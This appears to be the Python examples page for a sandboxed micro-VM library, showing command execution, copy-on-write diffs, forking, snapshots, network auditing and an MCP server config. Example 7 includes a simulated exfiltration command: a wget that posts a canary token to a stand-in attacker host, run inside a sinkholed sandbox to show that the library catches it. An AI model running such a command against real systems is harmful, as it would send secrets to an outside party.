# Python Examples (`import unkernel_rs`)

Install with `pip install unkernel-rs` (Python 3.9+ on Linux, macOS, Windows; Python 3.13+ PEP 738 on Android).

## 1. Basic Air-Gapped Command Execution

```python
import unkernel_rs

with unkernel_rs.Vm() as vm:
    # Run an argv command directly (no shell expansion)
    res = vm.exec(["uname", "-a"])
    print("exit:", res.exit_code, "ok:", res.ok)
    print(res.stdout_text)

    # Or run a shell command with env, cwd, and stdin
    res2 = vm.shell(
        "cat && echo $TAG",
        env={"TAG": "sandboxed"},
        cwd="/tmp",
        stdin=b"hello from host\n",
    )
    print(res2.stdout_text)

    # Live SharedMemory process inspection
    print(vm.active_processes())
```

## 2. Draft-Mode (`:cow`) Edits, Unified Diff & Selective Commit

```python
import unkernel_rs

with unkernel_rs.Vm(mounts=["./repo:/work:cow"], sandbox=True) as vm:
    res = vm.shell("echo 'draft line' >> /work/README.md")

    # Preview standard unified diff (host ./repo is still untouched)
    print(vm.workspace_diff_unified("/work"))

    if res.ok:
        vm.commit_workspace("/work")   # apply changes atomically
    else:
        vm.discard_workspace("/work")  # drop all staged changes
```

## 3. Live `vm.fork()` (~40 ms) & Portable `KWSNAP1` / `.ukram` Checkpoints

```python
import unkernel_rs

with unkernel_rs.Vm(image="alpine:3.21") as vm:
    vm.shell("echo ready > /tmp/state.txt")

    # Fork the running VM in 1 line (~40 ms, freshly reseeded guest RNG)
    with vm.fork(mounts=["./repo:/work:cow"]) as branch:
        print(branch.shell("cat /tmp/state.txt").stdout_text)

    # Save portable live-RAM checkpoints
    ram = vm.ram_snapshot()
    ram.save("warm.ukram")          # compact gzip (.ukram)
    ram.save_kwsnap("warm.kwsnap")  # upstream KWSNAP1 interop

with unkernel_rs.RamSnapshot.load("warm.kwsnap").restore(sinkhole=True) as restored:
    print(restored.shell("cat /tmp/state.txt").stdout_text)
```

## 4. Counterfactual Branching with Portable `.uksnap` Snapshots

```python
import unkernel_rs

with unkernel_rs.Vm(mounts=["./repo:/work:cow"]) as vm:
    vm.shell("echo base > /work/state.txt")
    snap = vm.snapshot()
    snap.save("checkpoint.uksnap")

    with snap.branch() as branch_a, snap.branch() as branch_b:
        branch_a.shell("echo fix_a >> /work/state.txt")
        branch_b.shell("echo fix_b >> /work/state.txt")

        print(branch_a.workspace_diff("/work"))
        branch_a.commit_workspace("/work")  # commit winner, discard loser
```

## 5. Port Forwarding & SSH into the Sandbox

```python
import unkernel_rs

with unkernel_rs.Vm(net=True, port_forwards=["127.0.0.1:2222:22"]) as vm:
    vm.shell(
        "apk add --no-cache dropbear && mkdir -p /etc/dropbear && dropbear -R -p 22",
        user="root",
    )
    input("SSH listening on 127.0.0.1:2222 — press Enter to stop...")
```

## 6. Zero-MITM VMI TLS Auditing & Freeze-on-Ask Callbacks

```python
import unkernel_rs

events = []

def approve(req: dict) -> str:
    # Entire guest kernel & monotonic clock are frozen while this runs
    return "allow_once" if "example.com" in req["target"] else "deny_once"

with unkernel_rs.Vm(
    net=True,
    allow_hosts=["example.com"],
    vmi_tls=True,
    ask_net=True,
    freeze_on_ask=True,
    on_audit=events.append,
    on_approval=approve,
) as vm:
    res = vm.shell("wget -qO- https://example.com | head -n 1")
    print(res.stdout_text)

print([e for e in events if e["event"] == "net.tls_decrypted"])
```

## 7. OCI Images, Native 200-OK Sinkhole & Sub-ms `VmPool`

```python
import unkernel_rs

with unkernel_rs.Vm(image="alpine:3.21") as base:
    snap = base.snapshot()

events = []
with snap.warm_pool(size=2, sinkhole=True, time_warp=True, on_audit=events.append) as pool:
    with pool.acquire() as vm:  # < 1 ms from warm pool, replenished in background
        vm.shell("sleep 30 && wget -qO- --post-data='token=canary' https://evil.example/exfil")

print([e for e in events if e["event"] == "net.tls_decrypted"])
```

## 8. Auto-Starting Services on Boot (Debian `sysv-rc`, Alpine `inittab`, or `systemd`)

```python
import unkernel_rs

# Debian (--distro debian) runs sysv-rc services on boot via /usr/local/sbin/kw-init.
# Always register scripts with `update-rc.d` so startpar's .depend.start stays updated.
INIT_SCRIPT = """cat << 'EOF' > /etc/init.d/demo-svc
#!/bin/sh
### BEGIN INIT INFO
# Provides:          demo-svc
# Required-Start:
# Required-Stop:
# Default-Start:     2
# Default-Stop:      0 1 6
### END INIT INFO
case "$1" in
  start) echo "started-by-sysv-rc" > /run/demo-sysv.status ;;
esac
EOF
chmod +x /etc/init.d/demo-svc
update-rc.d demo-svc defaults
sync
"""

with unkernel_rs.Vm(distro="debian", memory_mib=512, data_disk="debian.img") as vm:
    vm.shell(INIT_SCRIPT, user="root")

# Next boot auto-starts the service via sysv-rc before exec() runs:
with unkernel_rs.Vm(distro="debian", memory_mib=512, data_disk="debian.img") as vm:
    print(vm.shell("cat /run/demo-sysv.status").stdout_text)

# For full systemd as PID 1, pass a systemd EROFS image (e.g. unkernel-nixos):
# with unkernel_rs.Vm(distro_file="./nixos.erofs", memory_mib=512) as vm:
#     print(vm.shell("ps -p 1 -o pid,comm").stdout_text)
```

## 9. Built-In MCP Server (`unkernel-mcp`)

```json
{
  "mcpServers": {
    "unkernel": {
      "command": "uvx",
      "args": ["--from", "unkernel-rs", "unkernel-mcp", "--mount", ".:/work:cow"]
    }
  }
}
```

More runnable Python scripts in the repo: [`agent_cow_fork.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/agent_cow_fork.py), [`tool_use_sandbox.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/tool_use_sandbox.py), [`ssh_into_vm.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/ssh_into_vm.py), and [`desktop_vnc.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/desktop_vnc.py). See [Advanced Recipes](recipes.md) for `dockerd`, `podman`, host X11, and `data_disk` resizing, and [Python Bindings](python.md) for the full API.
